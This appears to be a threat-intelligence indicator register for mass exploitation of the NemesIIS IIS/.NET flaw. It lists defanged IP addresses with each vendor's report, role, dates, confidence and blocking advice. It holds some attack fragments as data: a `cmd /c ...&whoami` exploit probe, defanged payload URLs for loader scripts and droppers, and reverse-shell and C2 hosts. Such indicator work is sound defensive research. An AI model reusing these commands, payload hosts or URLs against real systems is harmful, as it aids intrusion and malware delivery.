- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: exploit_source; first-hand, confidence low; Field Effect (IOC table): one of five exploit sources rotating every few requests while sending an `X-C` command. Our reading: one of the five addresses that rotated every one to three requests while running an `X-C` command on one monitored server on 2026-12-11 (Update 10: ten requests from five addresses); the IOC table gives no date. Our lookup (RDAP, 2026-12-19): in 192.42.116.0/24, registered as TOR-EXIT-AND-MORE, a Tor exit network, so shared by many users.

### `194.36.178[.]241`

type: ipv4

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-11; report date 2026-12-12; roles: c2; first-hand, confidence medium; Huntress IOC CSV (added 2026-12-11): C2 used by `nms_stage.exe` (SHA-256 65fd3e98119cdbbc9d47e6c521e35f3f382fadad31a3053bc019bdbf57ad687a), including `ftp://194.36.178[.]241/upsupx3.txt`, which has no row because the `url` type is http(s) only. Vantage not stated; hosting not stated.

### `195.178.110[.]106`

type: ipv4 · ⚠ Do not block

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: scanner; first-hand, confidence medium; Field Effect (honeypot sensors, which cannot be exploited, so nothing ran; IOC table): sent requests from NemesIIS-related tools but no exploit request; Field Effect suggests some tools check whether a server runs IIS before exploiting. Hosting not stated.

### `196.251.102[.]210`

type: ipv4

- [Datadog](https://securitylabs.datadoghq.com/articles/nemesiis-exploitation-and-detection/); first reported 2026-12-11; report date 2026-12-11; roles: c2, payload_host; first-hand, confidence medium; Datadog IOC table (vantage not stated): "Metasploit + XMRig host", "Rozena Windows C2"; the file table lists a Meterpreter DLL that communicates with it and an ELF downloaded from it (payload host, our reading). Hosting not stated.

### `198.200.58[.]21`

type: ipv4 · clusters: [C-12](clusters/C-12-c05-xmrig-installer.md) (medium)

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: payload_host; first-hand, confidence medium; Acronis (endpoint telemetry; IOC table "installer and pool", given for 45.39.198[.]18, 198.200.58[.]21 and c05[.]45-39-198-18[.]sslip[.]io together): later source of the c05 operator (Acronis clustering confidence: high; ours: medium)'s `install.ps1`, after 45.39.198[.]18. Sophos's bulk IOC list has `install.ps1` URLs on this address. Hosting not stated.
- [Field Effect (via researchers)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: payload_host; relayed, confidence medium; Field Effect relays unnamed researchers (IOC table): cryptomining infrastructure (Acronis's later `install.ps1` source).

### `198.211.104[.]54`

type: ipv4 · clusters: [C-01](clusters/C-01-sorry-loader-kit.md) (high)

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-12; report date 2026-12-12; roles: c2; first-hand, confidence medium; Huntress (sample analysis): beacon target of the encryptor's SendInfo routine, which sends a raw HTTP `GET /favicon.ico` with a spoofed `Host: google[.]com` and a User-Agent beginning `Chrome-`. The port was not recovered; the author calls the idea that host data or key material rides in the User-Agent their own inference. Hosting not stated by Huntress; DigitalOcean address space per our lookup (ARIN RDAP, 2026-12-13).; first seen 2026-12-12
- [Unit 42](https://unit42.paloaltonetworks.com/nemesiis-cve-2026-142748/); first reported 2026-12-12; report date 2026-12-13; roles: payload_host, c2, exploit_source; first-hand, confidence medium; Unit 42 (honeypot: its unpatched Exchange server, network capture): IOC table says payload host and encryptor communication, also an exploit source. It served `data.js` (hxxp://198.211.104[.]54/data.js), the encryptor beacons progress to it as `/favicon.ico` requests with status, host name and user name in the User-Agent, and on 2026-12-13 the exploit requests of what Unit 42 calls the Sorry operator came directly from it. Hosting not stated in the text; DigitalOcean address space per our lookup (ARIN RDAP, 2026-12-13).; first seen 2026-12-12; last seen 2026-12-13; SAME-EVENT?: Lupovis (via r3nzsec) (r3nzsec's 2026-12-12 Exchange trap case; see C-01)
- [Lupovis](https://www.lupovis.io/blog/nemesiis-sorry-ransomware-loader); first reported 2026-12-13; report date 2026-12-13; roles: exploit_source, payload_host; first-hand, confidence medium; Lupovis sensor network (exploit requests its sensors received; Lupovis did not fetch the payloads): exploit source of 6 runs of the 57-request loader kit against IIS, Ivanti service management and SharePoint sensors, 2026-12-11T22:18Z to 2026-12-12T22:04Z, each carrying its own payload URL hxxp://198.211.104[.]54/data.js in a random `X-` header; the same URL was also carried by the 3 runs from 168.144.137[.]247 through 2026-12-13T10:49Z (so last seen is the last run naming it); Lupovis calls it the payload host; it did not fetch the payload, so that rests on the URL and the public case (our reading). Lupovis reads its 04:51 run, 21 minutes into the public infection, as the operator spraying while the Exchange server was being encrypted (Lupovis's reading). Lupovis: a DigitalOcean droplet in the US with only ports 22 and 80 open and the stock Apache2 Ubuntu page on port 80.; first seen 2026-12-11T22:18Z; last seen 2026-12-13T10:49Z
- [Lupovis (via r3nzsec)](https://www.lupovis.io/blog/nemesiis-sorry-ransomware-loader); first reported 2026-12-13; report date 2026-12-13; roles: payload_host; relayed, confidence medium; Lupovis relays researcher r3nzsec's timeline of an Exchange server r3nzsec runs as a trap: on 2026-12-12 at 04:30 UTC the server fetched hxxp://198.211.104[.]54/data.js after a NemesIIS request from a DigitalOcean server (168.144.137[.]247), before Sorry ransomware ran; r3nzsec's diagram shows the loader pointing at this address. Not this source's own sighting.; first seen 2026-12-12T04:30Z; SAME-EVENT?: Unit 42 (its 2026-12-12 Sorry intrusion on an Exchange server, its honeypot per its 2026-12-13 update; see C-01)

### `198.46.87[.]192`

type: ipv4 · ⚠ Do not block

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-14; report date 2026-12-16; roles: exploit_source; first-hand, confidence medium; Field Effect (honeypot sensors and victim telemetry; Update 10): the first source to send NemesIIS exploit requests to Field Effect's sensors, at 2026-12-10T02:59Z with user agent `Mozilla/5.0 (NemesIIS)`; on one monitored server it sent an in-process probe at 2026-12-13T19:40Z and returned at 2026-12-14T01:41Z to run a command through the `X-C` header in the `KH-END` wrapper (the `whoami` was blocked and the server isolated). Exploit and command attempts only, no payload; hosting not stated.; first seen 2026-12-10T02:59Z; last seen 2026-12-14T01:41Z

### `2.57.122[.]129`

type: ipv4 · clusters: [C-13](clusters/C-13-wx-hta-miner.md) (medium)

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: payload_host, mining_pool; first-hand, confidence medium; Acronis (endpoint telemetry; IOC table "HTA, scripts, miner and pool (ports 9099, 8080, 2052, 2082, 2086, 2095, 8880)"): server of the wx operator, active from 11:20 UTC on 2026-12-10 (Acronis clustering confidence: high; ours: medium), whose `mshta` command fetches an HTA dropper from port 9099. Sophos's bulk IOC list has about 50 URLs on this address. Hosting not stated.; first seen 2026-12-10T11:20Z
- [Field Effect (via researchers)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: payload_host, mining_pool; relayed, confidence medium; Field Effect relays unnamed researchers (IOC table): cryptomining infrastructure (Acronis's wx HTA miner server).

### `202.162.101[.]218`

type: ipv4 · ⚠ Do not block

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: scanner; first-hand, confidence medium; Field Effect (honeypot sensors, which cannot be exploited, so nothing ran; IOC table): sent requests from NemesIIS-related tools but no exploit request; Field Effect suggests some tools check whether a server runs IIS before exploiting. Hosting not stated.

### `203.55.81[.]2`

type: ipv4 · ⚠ Do not block

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: exploit_source; first-hand, confidence medium; Field Effect (IOC table): one of five exploit sources rotating every few requests while sending an `X-C` command. Our reading: one of the five addresses that rotated every one to three requests while running an `X-C` command on one monitored server on 2026-12-11 (Update 10: ten requests from five addresses); the IOC table gives no date. Our lookup (RDAP, 2026-12-19): registered to MOJI SAS (France); hosting type not stated.

### `206.189.117[.]150`

type: ipv4 · ⚠ Do not block

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: exploit_source; first-hand, confidence medium; Field Effect (IOC table; vantage not stated): exploit probing on 2026-12-13. Probes only; hosting not stated.; first seen 2026-12-13; last seen 2026-12-13

### `206.206.125[.]75`

type: ipv4 · ⚠ Do not block

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-11; report date 2026-12-11; roles: c2; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-11) (vantage not stated): "found in" `sspicli.dll` (`b904104a…`). Sophos gives no role; our reading: a C2 address in the sample. Not listed as C2, so not blockable on this listing alone. Hosting not stated.

### `211.167.49[.]15`

type: ipv4 · ⚠ Do not block

- [Rapid7](https://www.rapid7.com/blog/post/etr-nemesiis-cve-2026-142748-critical-unauthenticated-remote-code-execution-in-microsoft-net-framework/); first reported 2026-12-11; report date 2026-12-11; roles: exploit_source; first-hand, confidence medium; Rapid7 IOC list, under "Threat actor source IP addresses" (vantage not stated; our reading: sources of exploit requests in Rapid7 customer environments). Rapid7 does not say what each address sent or whether it delivered a payload. Hosting not stated. Added on 2026-12-11.

### `23.129.64[.]180`

type: ipv4 · ⚠ Do not block

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: exploit_source; first-hand, confidence low; Field Effect (IOC table): one of five exploit sources rotating every few requests while sending an `X-C` command. Our reading: one of the five addresses that rotated every one to three requests while running an `X-C` command on one monitored server on 2026-12-11 (Update 10: ten requests from five addresses); the IOC table gives no date. Our lookup (RDAP, 2026-12-19): registered to Emerald Onion (EMERALD-ONION-TOR1), a Tor exit operator, so shared by many users.

### `23.166.88[.]129`

type: ipv4 · ⚠ Do not block

- [Rapid7](https://www.rapid7.com/blog/post/etr-nemesiis-cve-2026-142748-critical-unauthenticated-remote-code-execution-in-microsoft-net-framework/); first reported 2026-12-09; report date 2026-12-11; roles: exploit_source; first-hand, confidence medium; Rapid7 IOC list, under "Threat actor source IP addresses" (vantage not stated; our reading: sources of exploit requests in Rapid7 customer environments). Rapid7 does not say what each address sent or whether it delivered a payload. Hosting not stated.; SAME-EVENT?: Sophos (Sophos's IOC CSV of 2026-12-11 lists the same value with no date or activity, very likely copied from this list, our reading)
- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-11; report date 2026-12-11; roles: other; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-11), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given), one of 16 addresses listed together. Rapid7 lists the same 16 addresses (its 2026-12-09 list); Sophos's 16 match it exactly, including 67.220.7[.]79, which Rapid7 corrected to 67.220.72[.]79 on 2026-12-11. Our reading: Sophos very likely copied Rapid7's list, so this is not independent corroboration of Rapid7. Sophos gives no role for it; Rapid7 lists it under "Threat actor source IP addresses" (our reading: an exploit source). Hosting not stated.; SAME-EVENT?: Rapid7 (very likely a copy of Rapid7's 2026-12-09 list, our reading, so the same sightings)

### `23.166.88[.]228`

type: ipv4 · ⚠ Do not block

- [Rapid7](https://www.rapid7.com/blog/post/etr-nemesiis-cve-2026-142748-critical-unauthenticated-remote-code-execution-in-microsoft-net-framework/); first reported 2026-12-09; report date 2026-12-11; roles: exploit_source; first-hand, confidence medium; Rapid7 IOC list, under "Threat actor source IP addresses" (vantage not stated; our reading: sources of exploit requests in Rapid7 customer environments). Rapid7 does not say what each address sent or whether it delivered a payload. Hosting not stated.; SAME-EVENT?: Sophos (Sophos's IOC CSV of 2026-12-11 lists the same value with no date or activity, very likely copied from this list, our reading)
- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-11; report date 2026-12-11; roles: other; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-11), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given), one of 16 addresses listed together. Rapid7 lists the same 16 addresses (its 2026-12-09 list); Sophos's 16 match it exactly, including 67.220.7[.]79, which Rapid7 corrected to 67.220.72[.]79 on 2026-12-11. Our reading: Sophos very likely copied Rapid7's list, so this is not independent corroboration of Rapid7. Sophos gives no role for it; Rapid7 lists it under "Threat actor source IP addresses" (our reading: an exploit source). Hosting not stated.; SAME-EVENT?: Rapid7 (very likely a copy of Rapid7's 2026-12-09 list, our reading, so the same sightings)

### `23.166.88[.]28`

type: ipv4 · ⚠ Do not block

- [Rapid7](https://www.rapid7.com/blog/post/etr-nemesiis-cve-2026-142748-critical-unauthenticated-remote-code-execution-in-microsoft-net-framework/); first reported 2026-12-09; report date 2026-12-11; roles: exploit_source; first-hand, confidence medium; Rapid7 IOC list, under "Threat actor source IP addresses" (vantage not stated; our reading: sources of exploit requests in Rapid7 customer environments). Rapid7 does not say what each address sent or whether it delivered a payload. Hosting not stated.; SAME-EVENT?: Sophos (Sophos's IOC CSV of 2026-12-11 lists the same value with no date or activity, very likely copied from this list, our reading)
- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-11; report date 2026-12-11; roles: other; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-11), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given), one of 16 addresses listed together. Rapid7 lists the same 16 addresses (its 2026-12-09 list); Sophos's 16 match it exactly, including 67.220.7[.]79, which Rapid7 corrected to 67.220.72[.]79 on 2026-12-11. Our reading: Sophos very likely copied Rapid7's list, so this is not independent corroboration of Rapid7. Sophos gives no role for it; Rapid7 lists it under "Threat actor source IP addresses" (our reading: an exploit source). Hosting not stated.; SAME-EVENT?: Rapid7 (very likely a copy of Rapid7's 2026-12-09 list, our reading, so the same sightings)

### `23.166.88[.]6`

type: ipv4 · ⚠ Do not block

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: exploit_source; first-hand, confidence medium; Field Effect (IIS logs and endpoint telemetry of one exploited server): sent at 2026-12-09T08:56Z a probe whose injected code runs entirely inside `w3wp.exe`, starts no child process and adds an `X-Marker` response header with a random value; sent over HTTP (HTTP 200) and over HTTPS 44 seconds later (HTTP 500, which does not show the code failed). Field Effect advises blocking it but matching on request patterns, since source addresses change between operators. A check only, with no payload reported (our reading). Hosting not stated.; first seen 2026-12-09T08:56Z

### `34.47.245[.]141`

type: ipv4 · ⚠ Do not block

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: exploit_source; first-hand, confidence medium; Field Effect (honeypot sensors, which cannot be exploited, so nothing ran; IOC table): exploit source of a payload that would run `whoami` through `WScript.Shell` and return `X-Marker: PWNED-` and the user name. Our lookup (RDAP, 2026-12-19): registered to Google LLC (GOOGL-2), a cloud range.

### `34.84.39[.]66`

type: ipv4 · ⚠ Do not block

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: exploit_source; first-hand, confidence medium; Field Effect (honeypot sensors, which cannot be exploited, so nothing ran; IOC table): exploit source of a payload that would run `whoami` through `WScript.Shell` and return `X-Marker: PWNED-` and the user name. Hosting not stated.

### `34.92.109[.]73`

type: ipv4 · ⚠ Do not block

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: exploit_source; first-hand, confidence medium; Field Effect (honeypot sensors, which cannot be exploited, so nothing ran; IOC table): exploit source of a payload that would run `whoami` through `WScript.Shell` and return `X-Marker: PWNED-` and the user name. Hosting not stated.

### `38.102.85[.]181`

type: ipv4

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-09; report date 2026-12-12; roles: c2; first-hand, confidence medium; Huntress (victim telemetry): host associated with `Invoke-ConPtyShell` interactive reverse-shell activity. Huntress does not give its exact role (our reading: likely the reverse-shell endpoint). Hosting not stated.; SAME-EVENT?: Field Effect (via researchers) (Field Effect relays unnamed researchers in wording that matches this report; very likely the same incident, not a second one)
- [Field Effect (via researchers)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: c2; relayed, confidence medium; Field Effect relays unnamed researchers (Update 4 and IOC table; vantage not stated) in wording that matches Huntress's report (our reading): Invoke-ConPtyShell host. Hosting not stated.; SAME-EVENT?: Huntress (Field Effect's relay matches Huntress's report; very likely the same incident, not a second one)

### `38.107.226[.]234`

type: ipv4 · ⚠ Do not block

- [Rapid7](https://www.rapid7.com/blog/post/etr-nemesiis-cve-2026-142748-critical-unauthenticated-remote-code-execution-in-microsoft-net-framework/); first reported 2026-12-09; report date 2026-12-11; roles: exploit_source; first-hand, confidence medium; Rapid7 IOC list, under "Threat actor source IP addresses" (vantage not stated; our reading: sources of exploit requests in Rapid7 customer environments). Rapid7 does not say what each address sent or whether it delivered a payload. Hosting not stated.; SAME-EVENT?: Sophos (Sophos's IOC CSV of 2026-12-11 lists the same value with no date or activity, very likely copied from this list, our reading)
- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-11; report date 2026-12-11; roles: other; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-11), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given), one of 16 addresses listed together. Rapid7 lists the same 16 addresses (its 2026-12-09 list); Sophos's 16 match it exactly, including 67.220.7[.]79, which Rapid7 corrected to 67.220.72[.]79 on 2026-12-11. Our reading: Sophos very likely copied Rapid7's list, so this is not independent corroboration of Rapid7. Sophos gives no role for it; Rapid7 lists it under "Threat actor source IP addresses" (our reading: an exploit source). Hosting not stated.; SAME-EVENT?: Rapid7 (very likely a copy of Rapid7's 2026-12-09 list, our reading, so the same sightings)

### `38.114.120[.]119`

type: ipv4 · ⚠ Do not block

- [Rapid7](https://www.rapid7.com/blog/post/etr-nemesiis-cve-2026-142748-critical-unauthenticated-remote-code-execution-in-microsoft-net-framework/); first reported 2026-12-09; report date 2026-12-11; roles: exploit_source; first-hand, confidence medium; Rapid7 IOC list, under "Threat actor source IP addresses" (vantage not stated; our reading: sources of exploit requests in Rapid7 customer environments). Rapid7 does not say what each address sent or whether it delivered a payload. Hosting not stated. Field Effect reports the same address (its own row).; SAME-EVENT?: Sophos (Sophos's IOC CSV of 2026-12-11 lists the same value with no date or activity, very likely copied from this list, our reading)
- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: exploit_source; first-hand, confidence medium; Field Effect (IIS logs and endpoint telemetry of one exploited server): at 2026-12-09T09:47Z sent `cmd /c echo NEMESIIS-RCE:88s49DGP-%USERNAME%&whoami` to several WinSxS folder paths; 404s for absent builds, HTTP 200 for the installed one, which ran the command. Field Effect advises blocking it. A check only, with no payload reported (our reading). Hosting not stated.; first seen 2026-12-09T09:47Z
- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-11; report date 2026-12-11; roles: other; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-11), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given), one of 16 addresses listed together. Rapid7 lists the same 16 addresses (its 2026-12-09 list); Sophos's 16 match it exactly, including 67.220.7[.]79, which Rapid7 corrected to 67.220.72[.]79 on 2026-12-11. Our reading: Sophos very likely copied Rapid7's list, so this is not independent corroboration of Rapid7. Sophos gives no role for it; Rapid7 lists it under "Threat actor source IP addresses" (our reading: an exploit source). Hosting not stated.; SAME-EVENT?: Rapid7 (very likely a copy of Rapid7's 2026-12-09 list, our reading, so the same sightings)

### `38.143.66[.]60`

type: ipv4 · ⚠ Do not block

- [Rapid7](https://www.rapid7.com/blog/post/etr-nemesiis-cve-2026-142748-critical-unauthenticated-remote-code-execution-in-microsoft-net-framework/); first reported 2026-12-09; report date 2026-12-11; roles: exploit_source; first-hand, confidence medium; Rapid7 IOC list, under "Threat actor source IP addresses" (vantage not stated; our reading: sources of exploit requests in Rapid7 customer environments). Rapid7 does not say what each address sent or whether it delivered a payload. Hosting not stated.; SAME-EVENT?: Sophos (Sophos's IOC CSV of 2026-12-11 lists the same value with no date or activity, very likely copied from this list, our reading)
- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-11; report date 2026-12-11; roles: other; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-11), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given), one of 16 addresses listed together. Rapid7 lists the same 16 addresses (its 2026-12-09 list); Sophos's 16 match it exactly, including 67.220.7[.]79, which Rapid7 corrected to 67.220.72[.]79 on 2026-12-11. Our reading: Sophos very likely copied Rapid7's list, so this is not independent corroboration of Rapid7. Sophos gives no role for it; Rapid7 lists it under "Threat actor source IP addresses" (our reading: an exploit source). Hosting not stated.; SAME-EVENT?: Rapid7 (very likely a copy of Rapid7's 2026-12-09 list, our reading, so the same sightings)

### `38.242.137[.]130`

type: ipv4 · clusters: [C-06](clusters/C-06-multi-port-payload-server.md) (high)

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-11; report date 2026-12-11; roles: payload_host; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-11), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given). Host of a `netsrv` miner URL that both Sophos and Huntress list (C-06); our reading: payload host. Hosting not stated.

### `38.33.137[.]165`

type: ipv4 · clusters: [C-09](clusters/C-09-cobalt-strike-swagger-beacon.md) (medium)

- [Rapid7](https://www.rapid7.com/blog/post/etr-nemesiis-cve-2026-142748-critical-unauthenticated-remote-code-execution-in-microsoft-net-framework/); first reported 2026-12-09; report date 2026-12-11; roles: payload_host, c2; first-hand, confidence medium; Rapid7 (telemetry from impacted customers, "some environments"; Rapid7 acquired and analysed the scripts and beacon): serves the PowerShell loader on port 30858 and is the beacon C2 on port 21053 (per its configuration). Rapid7's prose garbles the defanged address as `38[.]33[.1]37[.]165`; the IOC list and configuration give 38.33.137[.]165. Hosting not stated.

### `38.75.137[.]171`

type: ipv4 · ⚠ Do not block

- [Rapid7](https://www.rapid7.com/blog/post/etr-nemesiis-cve-2026-142748-critical-unauthenticated-remote-code-execution-in-microsoft-net-framework/); first reported 2026-12-09; report date 2026-12-11; roles: exploit_source; first-hand, confidence medium; Rapid7 IOC list, under "Threat actor source IP addresses" (vantage not stated; our reading: sources of exploit requests in Rapid7 customer environments). Rapid7 does not say what each address sent or whether it delivered a payload. Hosting not stated.; SAME-EVENT?: Sophos (Sophos's IOC CSV of 2026-12-11 lists the same value with no date or activity, very likely copied from this list, our reading)
- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-11; report date 2026-12-11; roles: other; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-11), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given), one of 16 addresses listed together. Rapid7 lists the same 16 addresses (its 2026-12-09 list); Sophos's 16 match it exactly, including 67.220.7[.]79, which Rapid7 corrected to 67.220.72[.]79 on 2026-12-11. Our reading: Sophos very likely copied Rapid7's list, so this is not independent corroboration of Rapid7. Sophos gives no role for it; Rapid7 lists it under "Threat actor source IP addresses" (our reading: an exploit source). Hosting not stated.; SAME-EVENT?: Rapid7 (very likely a copy of Rapid7's 2026-12-09 list, our reading, so the same sightings)

### `38.91.106[.]108`

type: ipv4 · ⚠ Do not block

- [Rapid7](https://www.rapid7.com/blog/post/etr-nemesiis-cve-2026-142748-critical-unauthenticated-remote-code-execution-in-microsoft-net-framework/); first reported 2026-12-09; report date 2026-12-11; roles: exploit_source; first-hand, confidence medium; Rapid7 IOC list, under "Threat actor source IP addresses" (vantage not stated; our reading: sources of exploit requests in Rapid7 customer environments). Rapid7 does not say what each address sent or whether it delivered a payload. Hosting not stated.; SAME-EVENT?: Sophos (Sophos's IOC CSV of 2026-12-11 lists the same value with no date or activity, very likely copied from this list, our reading)
- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-11; report date 2026-12-11; roles: other; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-11), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given), one of 16 addresses listed together. Rapid7 lists the same 16 addresses (its 2026-12-09 list); Sophos's 16 match it exactly, including 67.220.7[.]79, which Rapid7 corrected to 67.220.72[.]79 on 2026-12-11. Our reading: Sophos very likely copied Rapid7's list, so this is not independent corroboration of Rapid7. Sophos gives no role for it; Rapid7 lists it under "Threat actor source IP addresses" (our reading: an exploit source). Hosting not stated.; SAME-EVENT?: Rapid7 (very likely a copy of Rapid7's 2026-12-09 list, our reading, so the same sightings)

### `38.91.107[.]112`

type: ipv4 · ⚠ Do not block

- [Rapid7](https://www.rapid7.com/blog/post/etr-nemesiis-cve-2026-142748-critical-unauthenticated-remote-code-execution-in-microsoft-net-framework/); first reported 2026-12-09; report date 2026-12-11; roles: exploit_source; first-hand, confidence medium; Rapid7 IOC list, under "Threat actor source IP addresses" (vantage not stated; our reading: sources of exploit requests in Rapid7 customer environments). Rapid7 does not say what each address sent or whether it delivered a payload. Hosting not stated. The versions archived on 2026-12-10 and 2026-12-11 spell it `38.91.107.[.]112` (a defanging typo, our reading).; SAME-EVENT?: Sophos (Sophos's IOC CSV of 2026-12-11 lists the same value with no date or activity, very likely copied from this list, our reading)
- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-11; report date 2026-12-11; roles: other; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-11), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given), one of 16 addresses listed together. Rapid7 lists the same 16 addresses (its 2026-12-09 list); Sophos's 16 match it exactly, including 67.220.7[.]79, which Rapid7 corrected to 67.220.72[.]79 on 2026-12-11. Our reading: Sophos very likely copied Rapid7's list, so this is not independent corroboration of Rapid7. Sophos gives no role for it; Rapid7 lists it under "Threat actor source IP addresses" (our reading: an exploit source). Hosting not stated.; SAME-EVENT?: Rapid7 (very likely a copy of Rapid7's 2026-12-09 list, our reading, so the same sightings)

### `43.133.180[.]96`

type: ipv4 · ⚠ Do not block

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: exploit_source; first-hand, confidence medium; Field Effect (honeypot sensors, which cannot be exploited, so nothing ran; IOC table): host of one nemesiis-go exploitation run; Field Effect says each address was used for a single run, so the list is for reviewing past logs rather than blocking. Field Effect says 16 of the tool's addresses were on one cloud provider's Netherlands infrastructure, without saying which; hosting of this address not stated.

### `43.240.222[.]129`

type: ipv4

- [Lupovis (via r3nzsec)](https://www.lupovis.io/blog/nemesiis-sorry-ransomware-loader); first reported 2026-12-13; report date 2026-12-13; roles: other; relayed, confidence medium; Lupovis lists it among the indicators of researcher r3nzsec's Exchange trap case, with ports 8181 and 1999, and never saw it itself; Lupovis gives no role, activity or date: an attacker-run service in that case is our reading. Hosting not stated; Inner Mongolia Ruitong Network Technology address space per our lookup (APNIC RDAP, 2026-12-14).

### `45.138.12[.]48`

type: ipv4 · ⚠ Do not block

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: exploit_source; first-hand, confidence medium; Field Effect (honeypot sensors, which cannot be exploited, so nothing ran; Update 10 and IOC table): source of the Nx-zD operator, which sends an `Nx-zD` marker with an `X-NxD` header; Field Effect says the operator exploited a Joomla component from the same range in preceding weeks. Our lookup (RDAP, 2026-12-19): 45.138.12.0/24 is registered to TC DATACENTER LIMITED (Hong Kong), managed IP space.

### `45.138.12[.]6`

type: ipv4 · ⚠ Do not block

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: exploit_source; first-hand, confidence medium; Field Effect (honeypot sensors, which cannot be exploited, so nothing ran; Update 10 and IOC table): source of the Nx-zD operator, which sends an `Nx-zD` marker with an `X-NxD` header; Field Effect says the operator exploited a Joomla component from the same range in preceding weeks. Our lookup (RDAP, 2026-12-19): 45.138.12.0/24 is registered to TC DATACENTER LIMITED (Hong Kong), managed IP space.

### `45.248.159[.]181`

type: ipv4 · ⚠ Do not block

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: scanner; first-hand, confidence medium; Field Effect (honeypot sensors, which cannot be exploited, so nothing ran; IOC table): sent requests from NemesIIS-related tools but no exploit request; Field Effect suggests some tools check whether a server runs IIS before exploiting. Hosting not stated.

### `45.248.9[.]172`

type: ipv4

